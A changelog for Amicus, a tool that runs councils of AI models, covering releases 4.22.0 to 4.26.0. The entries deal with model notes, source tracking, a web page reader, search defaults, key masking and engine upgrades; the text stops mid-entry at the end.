# Changelog

All notable changes to Amicus are documented here. Format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versions follow semver.

## [Unreleased]

## [4.26.0] - 2026-12-29

Your notes about models now live in a file of your own that upgrades never replace, and a finished council tells you what
is worth adding to them. **If you had edited the council skill's `MODEL-NOTES.md`, look in the amicus config folder after
the upgrade:** your text is in `model-notes.md` there. If you use only the plugin, copy it yourself first. See Changed.

### Added

- **A finished council run lists facts about its seats worth remembering,** for example "cited 5 addresses, 5 of
  them with no record that it opened them", or that a seat delivered no review. They are in `run.json` as `lessons`, and
  `amicus_status` and `amicus_wait` return them. Pages a seat did not open are counted only when the seats had a tool to open
  them. For every ended council run these also return `notesFile`, the path of
  your own model notes, so that your agent can offer you a note. Only a run that reached its verdict has lessons, no model
  in the run is shown them, and reliability numbers do not change. See
  [docs/council.md § amicus council run](./docs/council.md#amicus-council-run). (#380)
- **`amicus council stats` shows task runs, under their own heading.** For each model: runs, seats that delivered,
  retries, and web addresses cited with no record that the seat opened them. There is no peer ranking and nothing here
  counts toward reliability. The MCP tool `amicus_council_stats` returns the same rows as `taskRuns`. The record is kept on your
  machine, in `council-task-runs.jsonl` in the config folder. See
  [docs/council.md § amicus council stats](./docs/council.md#amicus-council-stats). (#380)

### Changed

- **Upgrades now deliver new model notes, and your own notes move to the config folder.** An npm install or
  upgrade, and `amicus init`, replace the council skill's `MODEL-NOTES.md`. If you had edited it, it is first copied to
  `model-notes.md` in the amicus config folder (`~/.config/amicus` by default), or to `model-notes-2.md` (then `-3`, and
  so on) if that file already holds something else. Upgrades never change those files. If the copy cannot be made, your file is left as it was. npm hides
  install output by default, so look in the config folder rather than waiting for a message; `amicus init` does the
  same step and shows its messages. **If you use only the plugin, nothing is copied:** before you update it, copy your
  own notes from `skills/second-opinion/MODEL-NOTES.md` in the old plugin folder to `model-notes.md` in the config
  folder. (#380)
- **The shipped model notes are one page.** `MODEL-NOTES.md` now holds only what was measured about named models on
  councils. The general rules, the older notes and the changelog are gone from it. (#380)
- **The council skill reads both files and writes only yours.** Before a launch it reads the shipped page and your own
  notes. A lesson you approve after a run goes to `model-notes.md` in the config folder, never to the shipped page. (#380)
- **`docs/troubleshooting.md` has a new entry** for a model that refuses to work under `--agent Plan`. (#380)

### Fixed

- **A config folder that amicus creates is private to you.** Saving a key, the spend and council records and the record
  of a failed engine install could create it with the system's default permissions. A folder you already have keeps its
  permissions; `chmod 700 ~/.config/amicus` makes it private. On Windows nothing changes. (#380)
- **`amicus council stats` no longer prints control characters or hidden text in a model name.** The tables leave them out;
  `--json` and `amicus_council_stats` write them as JSON escapes, so the values are the same. (#380)

### Known limits of this release

- **Nothing points a council started without the council skill to the model notes before it runs.** Its result does name
  your own notes file.
- **A run's lessons leave out what its record cannot settle,** for example whose first attempt failed when the bench repeats
  a model, or a retry after a whole group of seats failed. No lesson does not mean no problem.
- **With a relative `AMICUS_CONFIG_DIR` your notes are not moved.** The old file stays as it was, without the new page. Use
  an absolute path.

## [4.25.0] - 2026-12-29

A page that a council seat cannot read now goes to an outside page reader, so the seat gets its text instead of an error.
**This changes what leaves your machine by default:** the addresses of such pages go to Parallel or Firecrawl, unless you
turn the page reader off. See Changed.

### Added

- **A page reader for council seats.** When a page a seat opens with `webfetch` fails, is a nearly empty web page
  (HTML with under 200 characters of text) or is a PDF, amicus gets its text from an outside service: Parallel first for web pages, Firecrawl first for
  PDFs, and the other one when the first has no usable text, or no more than a nearly empty page already had. You need no
  key: both have a free tier, with limits. A seat can ask for 8 pages, each service has
  20 seconds, and Firecrawl reads the first 30 pages of a PDF. The `pageReader` setting takes `"auto"`, `"parallel"`,
  `"firecrawl"` or `"off"`. It needs OpenCode's config folder to be prepared, and stays off where it cannot be, for
  example without access to npm. See [docs/configuration.md § Page reader](./docs/configuration.md#page-reader-pagereader). (#377)
- **You can save your own Firecrawl key.** `amicus key firecrawl <key>` tests the key for free and saves it, and
  `amicus key firecrawl --remove` removes it. The setup window takes it too, under "Web search and page reader (optional)".
  Pages then use your Firecrawl credits; amicus does not count them, and `--max-cost` does not limit them. See
  [docs/configuration.md](./docs/configuration.md#a-firecrawl-key). (#377)
- **The report says which service read a page,** for example "read through Firecrawl". One `Note:` per run says how many
  pages each service read for the seats that answered, and how often one refused because there were too many requests, or
  that the page reader did not run. The exit code does not change. `run.json` records the setting as `pageReader`, and
  `sources` gains `by`, `tried` and `readerLimited`. (#377)
- **`amicus doctor` has a "Page reader" row:** the services in use, whether each has a key, or why it is off. It warns when
  `OPENCODE_PURE` is set or a folder that amicus does not prepare is not ready, because the page reader then cannot start. (#377)

### Changed

- **The address of a page a council seat cannot read now goes to Parallel or Firecrawl by default.** This happens wherever
  the web search setting is on, also when it is Exa, for task runs and for review runs with `--tools webfetch`. The service
  gets the page's address without the part after `#`, and your key for it if there is one, and fetches the page itself.
  Pages that open normally are not sent. An address that amicus sees holds a password or a secret, or that is private, is
  not sent, but a secret in the path or under an ordinary name can be. When a page redirects, amicus checks every address it
  opens on the way, but not where the service itself is redirected. **To turn it off,** set `"pageReader": "off"` in
  `~/.config/amicus/config.json`; `"webSearch": "off"` also does it, unless you have set `pageReader`. A council whose models are all
  local does not use it by default. Judges, the chair, `amicus start`, `amicus fanout` and runs with `--agent` never do.
  See [PRIVACY.md](./PRIVACY.md#page-reader). (#377)
- **Your Parallel key now also serves the page reader,** saved or set in your environment, and those pages are billed to that
  Parallel account. A `FIRECRAWL_API_KEY` that is already in your environment is used too, and spends that account's
  credits. (#377)
- **A PDF that may not be sent to a page reader now gives the seat an error** instead of the PDF's raw data, for example one at
  a private address. With the page reader off, nothing changes. (#377)

### Fixed

- **A page that stalls half-way no longer hangs a seat** while the page reader is on. It ends after 15 seconds in which
  nothing arrives, or after 120 seconds in all; a slow page that keeps arriving still opens. (#377)

### Known limits of this release

- **The page reader is not used on an engine start that would have to wait for npm.** The run says so in a `Note:`. A package
  that you added by hand to OpenCode's folder and never installed is not always noticed: that start can be slow, or fail
  without access to npm.
- **A page that a site names after `#` in its address can stay nearly empty.** That part of the address is never sent, so the
  service cannot find the page, and the report still lists it as opened.
- **Scanned PDFs were not tested.** They have no text of their own to read.
- **What the services spend is not in a run's cost,** and `--max-cost` does not limit it.

## [4.24.0] - 2026-12-28

Council task runs can now search the web by default, and you can see which pages each seat really opened. The chair now
reads what the judges wrote, not only their votes. You can use your own Parallel key for search, and amicus masks keys in
more of what it prints and saves. **Two things change what leaves your machine:** search queries go to Parallel unless you
turn search off, and judges' notes and the addresses seats used can reach more of the models' providers. See Changed.

### Added

- **You can now see which web pages each council seat really opened.** The report has a new section, "Sources each seat
  opened", with the searches, the pages that opened or failed, and every address the seat cites, marked as opened,
  could not be opened, seen elsewhere (the briefing, another page or a file), seen only in search results, or not seen.
  The judges and the chair get each seat's counts and addresses, at most 40 per list, so those addresses now reach
  their providers too. They get the list of pages that opened normally only when the seat also cites an address marked
  not seen. (On a run with `--claude-review`, only the chair gets any of this.) In this summary a value in an address
  is masked when its parameter's name says it is a secret or a session id, and so is a key that amicus holds or knows by
  its form; any other secret in the path or under another name is not caught. The seat's own saved log keeps the address
  as written, keys included. `run.json` and `verdict.json` carry it as
  `sources`, and so does each `amicus fanout` leg that used the web or read a file showing an address it cites. Every
  session's saved log, and so `amicus read --conversation`, gains one line per web call saying how it went. A redirect,
  or a page with more than one address, can make an opened page look unseen. A run without web tools looks as it did
  before. See [docs/council.md](./docs/council.md#amicus-council-report) and [PRIVACY.md](./PRIVACY.md). (#379)
- **You can use your own Parallel key for web search.** Searches work without one. A key raises the limit, and your
  searches are then billed to your Parallel account; amicus does not count that money, and `--max-cost` does not limit it.
  `amicus key parallel <key>` tests the key for free and saves it, `amicus key parallel --remove` removes it, and the
  setup window takes it under "Web search (optional)". Saving a key does not turn search on or change the service, and a
  `PARALLEL_API_KEY` in your own environment is used first. amicus does not save an Exa key: a dropped connection shows
  that key to the model. See [docs/configuration.md](./docs/configuration.md#a-parallel-key). (#377)
- **`amicus doctor` has a "Web search" row:** the service searches use, whether it has a key, or why search is off. (#377)

### Changed

- **The chair now reads what the judges wrote, on review and task runs.** It used to get only their rankings and votes,
  so a warning every judge agreed with could go unmentioned. It now gets each judge's notes, up to 25,000 characters per
  judge, with a key from review letters to models, and after a debate the reason for each re-vote. Judges can quote your
  material and the files they opened, so those quotes now reach the chair's provider too. The chair's input grows,
  usually by a few thousand tokens. See [PRIVACY.md](./PRIVACY.md). (#378)
- **A task chair's RESIDUAL RISK section covers more.** It used to list only disputed claims. It now also covers what a
  judge could not verify and any caveat nobody resolved, even one everyone agreed with. "None" is still a valid answer;
  when a chair writes it although a claim could not be verified, the run adds a note naming the claim. The exit code
  does not change. (#378)
- **Council task runs can now search the web by default, through Parallel. You need no key.** Their search queries, which can
  quote your briefing, or files a seat read (on a run given local `--tools`, or a review run with `--tools websearch` and
  a copy of the repository), go to Parallel with a session id and the model's name. **To turn it off,** set
  `"webSearch": "off"` in `~/.config/amicus/config.json`. It covers council seats, from the CLI and the MCP server, but not
  `amicus start`, `amicus fanout` or a task run with `--agent`, which use the engine's own agents. An upgrade does not
  change it. A task run whose models are all local (bench, critic and chair) gets no search from the default: it searches
  only if you set `webSearch` to a service, turn on one of the engine's search variables, or pass `--tools websearch`.
  `"exa"` or `"parallel"` picks the service; a value amicus does not know, or a config file that is empty or that it
  cannot read, turns search off and says so. When amicus has to replace such a file, the new one has
  `"webSearch": "off"`. With no setting, the engine's own variables still count (`OPENCODE_ENABLE_EXA=1` keeps Exa;
  `OPENCODE_ENABLE_PARALLEL=0` turns search off unless another of these variables turns a service on). Review runs do not
  search unless you pass `--tools websearch`, judges and the chair never can (except on a task run with `--agent`, where
  every leg uses the engine's own agent), and `--tools websearch` while search is off is refused. `run.json` records the
  service used as `webSearch`. See [docs/configuration.md § Web search](./docs/configuration.md#web-search-websearch) and
  [PRIVACY.md](./PRIVACY.md#web-search). (#375, #376)
- **A council run says when searches were refused because there were too many.** One `Note:` gives the count and, for
  Parallel without a key, the command that saves your own. The report counts them with the failed searches, and
  `sources` has the number as `searches.limited`. A search that Exa refused counts as failed. The exit code does not
  change. (#377)

### Fixed

- **A review whose findings list had to be sent again now shows the list that is counted.** The judges and the chair used
  to read the original text while the new list was counted, so a finding could be judged without its reasons. The new
  list is added after the reviewer's own text, in `review-<seat>.md` too. (#242)
- **Keys are now masked in more of the errors and log lines that amicus prints and saves.** It masks every key it holds
  (your model providers', local providers' and web search keys), Tavily and Firecrawl keys, and a key after `Bearer` or
  `x-api-key:`. When the engine will not start because of a configuration file, the error no longer shows what the file
  says; it still names the file, and the line and column of a mistake. If a local provider's key is an ordinary word, such
  as `litellm-proxy`, that word is masked in errors too. **Still not masked:** a key shorter than 12 characters, unless
  its place or form gives it away; a key amicus does not hold and whose form it does not know; and, in a session's saved
  log (`conversation.jsonl`), the addresses and tool inputs a model wrote and its own words. The hint that shows which key
  is stored no longer shows a key of 8 characters or fewer in full. (#377)
- **A local provider named `parallel` or `exa` no longer has its key sent to that search service.** (#377)
- **`amicus key <id> --remove` no longer deletes a key that another local provider uses too.** When two providers read their
  key from the same variable, it stays for the other one, and amicus says so. (#377)
- **The test of an API key always ends within 10 seconds,** also when the answer comes in slowly. A key that could not be
  tested in that time is reported as not tested. (#377)

## [4.23.3] - 2026-12-26

A patch release about failures that hid their reason. More failed runs, fan-out waves and council seats now say why, and
the MCP server picks up a replaced key without a restart, unless the key came from the server's own environment. Some
runs that used to end `complete` now end as errors: see Changed.

### Changed

- **A headless run that had only reasoned when the provider's error came now ends as an error.** A solo run exits 1 and
  a fan-out leg counts as failed; both used to end `complete`, with the model's reasoning shown as the answer. A run
  that got past the error and went on reasoning still ends `complete`, and one that was aborted or timed out keeps that
  status. Because such a leg is now an error, `amicus fanout --retry-failed` runs it again, and with fallback on
  (`--fallback`, off by default) one stopped by a rate limit or an overload can be replaced by the next model in its
  fallback chain, which is a paid call of its own. Text that is only white space counts as no answer: a blank line before
  the error no longer makes the run end `complete`, and a run that completes with nothing else beside its reasoning shows
  that reasoning, marked as reasoning, where it said "No Output". (#372)
- **A failed run whose only output was its reasoning no longer has that reasoning as its summary**, one that ran out of
  output tokens (`OUTPUT_LENGTH`) included. `amicus fanout`, `amicus read <waveId>` and `amicus_read` show the reason it
  failed instead. With `--json`, `amicus start`, `continue` and `resume` give the reason in `error`, and `summary` holds
  their "No Output" placeholder text. The reasoning is still in the session's `conversation.jsonl`. (#372)
- **A failed solo run says why in plain words.** `amicus start`, `continue` and `resume` end a failed run with
  `Note: the run failed: <reason>` on stderr; before, only a JSON log line there gave the reason. `amicus read <id>` of a
  session that failed or crashed and has no summary prints its status and the reason, where it said that the session may
  not have been folded or printed an empty block. (#372)
- **Text left by a failed run no longer reads as its answer.** For a session that failed or crashed and has a summary,
  such as one whose resume failed after a good first run, `amicus read <id>` and `amicus_read` printed only that text.
  They now give the status and the reason first, then say that the text was saved before the failure and may be from an
  earlier run. In `amicus fanout` and `amicus read <waveId>` the section of a leg that failed or crashed and left
  text starts with its status and reason. (#372)
- **A council judge, debate defence or re-vote that the provider refuses this way is no longer asked again**, like any
  other one that ends in an error. A reviewer keeps its one retry. (#372)
- **`amicus_resume` and `amicus_continue` refuse a session that the same MCP server is still running in its own
  process.** Wait for it with `amicus_wait`, or stop it with `amicus_abort` and try again shortly.

### Fixed

- **A council names the provider's error when that is why a seat was lost.** When a credit or key refusal came after the
  model had only reasoned, the notice said that the seat "answered only in its reasoning channel" and left the refusal
  out. It now quotes the refusal. (#372)
- **A failed fan-out wave says why.** `amicus_status`, `amicus_wait` and `amicus status --json` said `Unknown error`
  even when its legs had recorded their reasons. Each failed leg now shows its own `reason`, one whose model could not be
  routed included, and the wave's `reason` is built from them. `Unknown error` is left for a wave in which no leg
  recorded one. A leg's `reason` is redacted in `amicus status --json` and `amicus watch --json` too. (#373)
- **A key you add, replace or remove is used by the next MCP tool call, without restarting the MCP server.** The server
  kept the keys it had read when it started. Runs already going keep their key. While the shared engine is busy with
  runs that use the old keys, new headless runs start a process of their own. A key that the server got from its
  environment, such as the `env` block of the MCP client's configuration, is not refreshed: change it there and restart
  the server. (#374)
- **An MCP caller sees why a council run was refused.** When the `council run` command that `amicus_council_run` starts
  refused the run, `amicus_status` and `amicus_wait` said only that the engine process had exited unexpectedly. They now
  give the command's own message and, when it has one, its advice on what to change (`error.hint` in `run.json`); both can
  name command-line flags. A refusal made before that command starts, such as
  an unsupported Node version, still gets the general message. (#328)
- **A headless session that the MCP server runs in its own process is locked while it runs**, as one
  started by `amicus start` is. A resume could start a second run on the same session.
- **A run that has just finished is no longer reported as crashed.** When a run's process had ended, `amicus_status` could
  write "exited unexpectedly" over the result, or the error, that the process had recorded a moment before. It now reads
  the record again first, for sessions, fan-out waves and councils. When a wave of another project has crashed, its
  unfinished legs are now marked as crashed too.
- **`amicus_status` shows the progress of a wave that belongs to another project.** Its legs read as just starting, with
  no messages and no cost, and were never flagged as stalled. A leg's row is now read from the wave's own project only, so
  a session elsewhere with the same id no longer lends it its model, status or reason.

## [4.23.2] - 2026-12-22

A patch release of fixes from an audit of the whole code base. Saving a key or a setting can no longer erase the
others when a file cannot be read for a moment, waiting on a resumed session returns the new answer, and
`amicus spend` misses fewer runs. Some commands now refuse input that they used to misread: see Changed.

### Added

- **`resumeFailed` in `amicus_status` and `amicus_wait`.** When a resume's process ends before it took the session
  over, this field says so and says that the result shown is from an earlier run.
- **`subtreeCost` in `amicus spend` and `amicus_spend`:** how much of a total was spent by subagents.

### Changed

- **Spend totals include what a headless run's subagents spent**, so totals for new runs that use subagents are higher
  than before. Rows already in the ledger are not changed. What the subagents of a window session spend is still not
  counted.
- **A busy `--opencode-port` is refused, and the process that holds the port is no longer killed.** The error names the
  port and the process id. `--opencode-port 0` still picks a free port.
- **`start`, `fanout`, `resume` and `continue` refuse a number flag that is not a valid number**, such as
  `--timeout abc` or a bare `--timeout`, before anything runs. The whole value must be a number, for `council run` and
  `pack save` too: `--timeout 1h` used to run with 1 minute, and `--max-cost 5x` meant 5. `--timeout 0.5` is now 30
  seconds; `--context-turns`, `--context-max-tokens` and `--opencode-port` must be whole numbers. A nameless
  `--exclude-mcp` is refused by those four commands too.
- **`amicus aliases --json`, `--review` and `--ui` fail when `config.json` cannot be read**, instead of showing no
  aliases. The plain listing still prints a notice.

### Fixed

- **A key file or `config.json` that cannot be read for a moment is no longer overwritten.** When another program (an
  antivirus, a sync client) held the file, saving one key could erase every other key, and the next command that saved
  a setting could replace the whole config. Amicus now stops, says why and leaves the file as it is. Key files are
  written atomically and symlinks are kept, a saved key replaces every duplicate line, and the setup window reports a
  key that it could not remove from OpenCode's `auth.json`. It also says so when your saved keys could not be read.
- **The setup window no longer replaces your default model behind your back**: not when your settings could not be read,
  not when the default has no card on the page, not when its key is missing, and not when it changed elsewhere while the
  window was open. It also says when the default model offered with a new key could not be stored, and Finish saves the
  free council together with your other choices, or nothing at all.
- **Waiting on a resumed or continued session returns the new run.** `amicus_wait` right after `amicus_resume` could
  return the previous answer, and right after `amicus_continue` it returned an error. When the resume did not start, the
  wait's `hint` says that the status shown is an earlier run's. The first record that the MCP server writes for a
  session it started never replaces the session's own.
- **A session in use keeps its lock.** The lock expired after 30 minutes (headless) or two hours (a window), even while
  the session was running. The process that holds it now refreshes it every minute and removes only its own lock. A
  computer that sleeps longer than that can still lose it. A lock file that cannot be read is no longer taken for an
  abandoned one: the command stops and says why.
- **The prompt of a headless `amicus resume` no longer about doubles with every resume.** The earlier conversation is
  sent as readable text, limited to about its newest 80,000 tokens, with a note when older messages were left out.
  Sessions that had already grown recover on their next resume. Tool calls no longer read as `undefined` in `continue`
  and in `amicus read --conversation`.
- **`amicus spend` misses fewer runs, and no longer counts a resumed session's earlier messages again.** A headless
  `amicus_start` that runs inside the MCP server now records its cost, and an interactive resume counts and logs only
  the new messages, plus once the cost of an earlier run that was never recorded. It also logs the last answers of a
  run that was cut off before it could log them. In most cases where an interrupted run's cost has to be left out, a
  notice says so.
- **Councils:** a reviewer that returns a finding that is not an object no longer crashes the run; a judge that lists a
  finding twice is asked to repair its answer instead of getting two votes; and the repair of a judge's second vote
  works for model ids that contain a dot.
- **`--exclude-mcp=name` excludes the server.** The `=` form was ignored.
- **A catalog refresh in which a provider fails keeps that provider's earlier models.** They never block a newer model
  of that provider, and `amicus models --check` and `amicus doctor` do not call an alias stale or drifted because of
  them, or rewrite one to them.
- **A pack whose `contextTurns` or `contextMaxTokens` is not a positive whole number is refused.** A 0 dropped the whole
  context, and another bad value could lift the limit.
- **A local model server that drops the connection mid-answer no longer hangs amicus.**

### Removed

- Unused model-fetching functions, and the `puppeteer` and `yaml` development dependencies.

## [4.23.1] - 2026-12-17

A patch release. `amicus doctor` now says where the engine keeps Amicus's sessions and names an OpenCode
config file that would stop every run, the privacy policy says where that session data is, and the
Council Review workflow's default bench seats MiniMax M4.

### Added

- **`amicus doctor` shows where the engine keeps sessions, and flags two things that break it**
  (BourbonDog/amicus issue 364). The `Engine database` row prints the path of `amicus.db` and flags it when it, or
  the shared `opencode.db`, is not a SQLite database (header only: it cannot tell an OpenCode 2 conversion).
  The `OpenCode config` row is an error for an OpenCode 2 `permissions` setting in any file the 1.19.6 engine
  refuses it from, a trusted project's included, and for a config file that is not valid JSON. A finding that stops every run is an error (exit 1), and
  `amicus doctor --cwd <path>` checks that project. Measured keyless: `scripts/probe-engine-config.js`.
- **PRIVACY.md says where the engine's session data is stored.**

### Changed

- **The Council Review workflow's default bench seats MiniMax M4 (`minimax`) in place of Gemini 4 Hydrogen.** The
  default is now `glm,minimax,gpt,deepseek`; the chair is unchanged. A repository that calls the workflow and relies
  on the default must bind `minimax` in its `.github/amicus-ci-aliases.json` on the base branch, or the pre-flight
  fails before any spend.

## [4.23.0] - 2026-12-15

An engine release. Amicus's engines now keep their sessions in their own database file, `amicus.db`,
instead of the `opencode.db` every OpenCode on the machine shares: OpenCode 2 converts that shared
file in place, and the 1.x engine amicus runs then fails on it (BourbonDog/amicus issue 364, step 1).
The one exception is an interactive resume of a session made before this release, which opens the
shared file, where that session is; the first entry under Changed says how such sessions resume.
The engine moves from opencode 1.18.15 to 1.19.6, the newest 1.x release (step 2): a global
OpenCode config written for OpenCode 2 no longer stops it at start unless it holds OpenCode 2
`permissions`, and a rate-limited request now ends its leg in seconds with the provider's error
instead of retrying without end. On a fresh runner, the Council Review GitHub Action no longer
records most legs' cost as unknown (B-CI-37).

### Changed

- **Amicus's engines keep their sessions in their own database file** (BourbonDog/amicus issue 364, step 1). Every
  engine Amicus starts now opens `amicus.db` in the engine's data folder (`$XDG_DATA_HOME/opencode/`, else
  `~/.local/share/opencode/`) instead of the `opencode.db` every OpenCode on the machine shares, except the one an
  interactive `resume` starts for a session made before this change (below). OpenCode 2 converts
  that shared file in place, and the 1.x engine Amicus runs then fails on it; with its own file Amicus keeps working
  when you install OpenCode 2. Measured keyless on 1.18.15 and 1.19.6 with `scripts/probe-engine-db.js`, which CI now
  runs on every push: the shared file is never created or touched, and with a shared file the engine cannot open
  (a stand-in for one OpenCode 2 converted) an Amicus engine still works. An `OPENCODE_DB` you set yourself keeps
  applying to your own OpenCode. The engine's log, tool output, snapshots and `auth.json` are still shared.
  - Sessions made before this change: `continue` and a headless `resume` work as before (they rebuild the
    conversation from Amicus's own files). An interactive `resume` reconnects to the engine's own session, so for a
    session made before the change Amicus starts that one engine on the shared file, where the session is. If the
    engine fails on that file with a database error (OpenCode 2, for one, converts it in place), the error says so and
    names `amicus continue <id> --prompt "…"` and `amicus resume <id> --no-ui`, which still work; any other start
    failure is reported as it is. A session with an engine session to reconnect to now records the file that
    engine session is in (`engineDb` in its `metadata.json`), fan-out and council legs included, since each leg is
    a session you can resume. A session `amicus continue` makes keeps no engine session to reconnect to, as
    before, so it has no record and needs none.
  - An Amicus copy from before this change, such as an MCP server's npx copy that has not updated yet, keeps its
    sessions in the shared file; this one finds them there, because they carry no `engineDb` record. The reverse does
    not work: that older copy cannot resume interactively a session this version made, so keep the copies on one
    version (`amicus doctor` warns when the MCP's npx copy runs a different engine version from the global install).
- **The engine moves from opencode 1.18.15 to 1.19.6** (`opencode-ai` and `@opencode-ai/sdk`, pinned exactly), the
  newest 1.x release; the 1.x line now gets critical fixes only. The step is within 1.x; OpenCode 2 is a
  different product line and is not adopted (BourbonDog/amicus issue 364).
  - **A global OpenCode config written for OpenCode 2 no longer stops the engine, with one exception.** The engine
    Amicus runs reads your global `opencode.json` (`$XDG_CONFIG_HOME/opencode/`, else `~/.config/opencode/`). On
    1.18.15 any key only OpenCode 2 knows (`agents`, `plugins`, `permissions` and others) made it exit at start
    ("Configuration is invalid … Unrecognized key"), so every Amicus run failed. 1.19.6 converts the OpenCode 2
    keys it supports (your OpenCode 2 `agents` appear beside the engine's own) and ignores the rest. OpenCode 2
    `permissions`, top-level or on an agent, still stop it at start, and Amicus's "Failed to start server" line
    carries the engine's message, which names the file and says to use 1.x `permission` rules instead. Measured
    keyless on both engines.
  - **A rate-limited request now fails the leg quickly, with the provider's error, instead of retrying without
    end.** Measured keyless against a provider that answers only HTTP 429 (`retry-after: 1`): 1.18.15 retried for
    the whole 150 s window (148 requests) and left the leg empty with no error, so only Amicus's no-output
    backstop ended it; 1.19.6 retries 5 times (about 9 s there) and then ends the turn with
    `APIError … statusCode 429` on the message. Measured end to end through Amicus's own start path and poller on
    1.19.6: the leg ended after 6 s, not timed out, with the provider's message as its error. A council seat lost
    this way gets the usual Stage-1 retry. Also measured: a response with a finish reason the engine does not
    know now continues with one more request instead of stopping on the partial text (both parts reach the leg's
    output); a 413 (request too large) is compacted and retried on both versions, unchanged.
  - **Qwen requests no longer carry the engine's own sampling defaults** (`temperature` 0.55, `top_p` 1), so the
    provider's defaults apply; every other request body Amicus's wire probes capture is unchanged
    (`scripts/probe-agent-wire.js`, `scripts/probe-wire-64k.js`, compared on both engines), and the full
    `scripts/probe-max-tokens.js` matrix still matches every filed row (60 matched, 0 mismatched). The engine's
    Windows binary grows from 179 MB to 213 MB.
  - The engine folder Amicus prepared for 1.18.15 keeps working: 1.19.6 does not install its plugin package again
    over the 1.18.15 one (measured: the folder was unchanged and the first reply took under a second). A 1.18.15
    engine and a 1.19.6 engine each open the other's sessions in one database file (measured), so a later 1.x
    engine step does not strand the sessions in `amicus.db`.

### Fixed

- **The Council Review GitHub Action prices its legs again on a fresh runner** (B-CI-37). Since 4.22.0, a council
  round on a runner could record cost `unknown` for every seat and judge whose model is newer than
  the price list built into the OpenCode engine. In run 49624922616 that was 8 of 9 legs; only the
  chair was priced. So the round exited 2, and its `--max-cost` ceiling bounded known spend only.
  The engine prices a model from `~/.cache/opencode/models.json` when that file exists, and
  otherwise from the list in its binary; it downloads the file itself when it starts. On a runner
  that is a race: when the first seat reaches the engine before the download lands, the engine
  keeps the built-in list for the whole run. Run 49635255009, an hour later, won the race and
  priced every leg. A new step, "Warm the engine's price list", downloads the same list from
  the same address before the council starts, writes it where the engine reads it, and prints each
  bench seat's price. A seat the list does not price is named in a warning before any spend. If
  the download fails, the step warns and the round runs as it did before. A leg that reports no
  usage, such as one the provider refuses before it starts, still records cost `unknown`: this
  release's own council round (run 49676931847) priced every leg but one, which OpenRouter refused
  for credit. The step is in the
  workflow, not in the npm package: this repository's council has run it since the fix merged, and
  a repository that calls the workflow at a release tag gets it with this release. With today's
  bench and its 64000-token budget, the output reserved per leg is the same with either list.

### Known limits of this release

- **The three `cross-spawn` 7.0.6 advisories stated for 4.18.0 are still open** in the locked
  production tree (npm rates one critical and two high): the engine SDK this release moves to,
  `@opencode-ai/sdk` 1.19.6, pins `cross-spawn` at exactly 7.0.6, as 1.18.15 did (BACKLOG B-ENG-7).

## [4.22.0] - 2026-12-14

An engine release. Before an engine starts for the first time, amicus now prepares the engine's
folder itself, out of process and with a one-line notice: the engine used to install its plugin
package from inside itself on its first start, and the session waited about a minute without a
word. The `gemini`, `gemini-pro` and `minimax` aliases move to Gemini 4 Hydrogen, Gemini 4 Neon and
MiniMax M4, which makes the built-in `frontier` and `budget` councils cost more; an alias you pinned
yourself keeps your model. A council run that ends with no verdict now fails the Council Review
check, unless `fail_on: none`. The rest are smaller fixes, and the Council Review GitHub Action now
cleans more of what it prints from a pull request. The upgrade notes under Changed cover the
aliases, the Google cost tiers, the opt-in fallback and the Council Review check.

### Added

- **Amicus now prepares the engine's folder itself, with a visible notice, before the engine's first start** (B-CL-32 (a)). On its first start the engine installs `@opencode-ai/plugin` into its config folder with npm running inside the engine, and a session waits on it without a word (about 51 s measured locally, about 100 s on a CI runner). Amicus now runs that install first, out of process, with a one-line notice on stderr; the same install took 5.8 s measured. `amicus doctor` has an "Engine prepared" row and `amicus doctor --fix` prepares at once, with the same notices on stderr; a folder amicus cannot write is skipped, as the engine skips it, and the row names it instead of warning; `amicus init` has an `engine` step; the MCP server prepares in the background at start and `amicus_status` shows an `enginePreparation` field while it runs, and `amicus_start` never waits for it. Before npm runs, amicus adds the plugin to the folder's `package.json` and marks the folder with a `.amicus-prepare-unfinished` file, which it removes once npm has finished and the folder is prepared (Fixed, below). A failed preparation is recorded, and for 24 hours amicus does not retry the folder that failed (`amicus doctor --fix` retries at once); one folder that fails does not stop amicus preparing the others. In a folder that failed, the engine then installs the package itself, as before, except in a folder that already passes the engine's own check (a stopped or failed npm can leave one half-done) and in a folder whose `package.json` amicus could not use, which the engine's own installer cannot use either: the failure line then says so and names `amicus doctor --fix`. One 300 s limit bounds the whole preparation, every folder's wait and npm together. A wait on another amicus that runs out, a preparation that runs out of time before npm ran, an npm that runs out of time after the preparation first spent part of its 300 s waiting for another amicus or preparing another folder, and a lock this amicus left behind that it cannot remove are not recorded and do not start the 24-hour wait. Any other npm that runs out of time is recorded, with npm's own limit in its cause. `AMICUS_ENGINE_PREPARE=0` turns all of it off. The plugin's install goes to the npm registry your npm is configured to use, the public one by default, and npm also installs any other package the folder's `package.json` already names, from wherever it names it (PRIVACY.md, "Engine preparation"). Details: docs/troubleshooting.md, "Preparing the engine".

### Changed

- **`gemini` now follows Gemini 4 Hydrogen, and `gemini-pro` follows Gemini 4 Neon** (#323). Gemini 4
  names its tiers after elements, not Flash and Pro, so neither alias's name pattern matched any
  Gemini 4 model, and both stayed on Gemini 3.8 Flash and 3.1 Pro Preview. Each pattern now also
  matches its tier: Hydrogen is Google's fast, cost-efficient Gemini 4 model and Neon sits between
  Hydrogen and Carbon. Carbon, Google's strongest reasoning model, and the deprecated Argon are left
  out on purpose. On OpenRouter, Hydrogen costs $1.50 / $7.50 per million input / output tokens
  (3.8 Flash: $0.83 / $4.13) and Neon $3 / $15 (3.1 Pro Preview: $2 / $12). `gemini-pro` is a seat
  of the built-in `frontier` council, so that council costs more. The second-opinion skill's model
  notes no longer say that the bare `gemini` alias gives Flash or that `gemini-pro` falls back to
  3.1 Pro.
- **`minimax` now follows MiniMax M4**, listed on OpenRouter on 2026-12-03, at $0.80 / $3.10 per
  million input / output tokens (M3: $0.30 / $1.20). `minimax` is a seat of the built-in `budget`
  council, so that council costs more; at this price minimax is no longer among the cheapest shipped
  aliases, and the budget council's seats were not re-picked.
- An alias you pinned yourself keeps your model. An alias that was following the shipped choice moves
  with it; `amicus aliases` shows which of yours are following and which are pinned.
- **Upgrade note: a Google key's cost tiers now pick Gemini 4 Hydrogen and Neon** (B-RC-8). The
  Google tier patterns are now anchored, and `balanced` and `frontier` use the `gemini` and
  `gemini-pro` aliases' own patterns, so `balanced` picks Gemini 4 Hydrogen and `frontier` picks
  Gemini 4 Neon. Before, 4.21.0 picked Gemini 3.8 Flash for `balanced` and
  `gemini-3.1-pro-preview-customtools`, a variant of 3.1 Pro Preview, for `frontier`; Hydrogen and
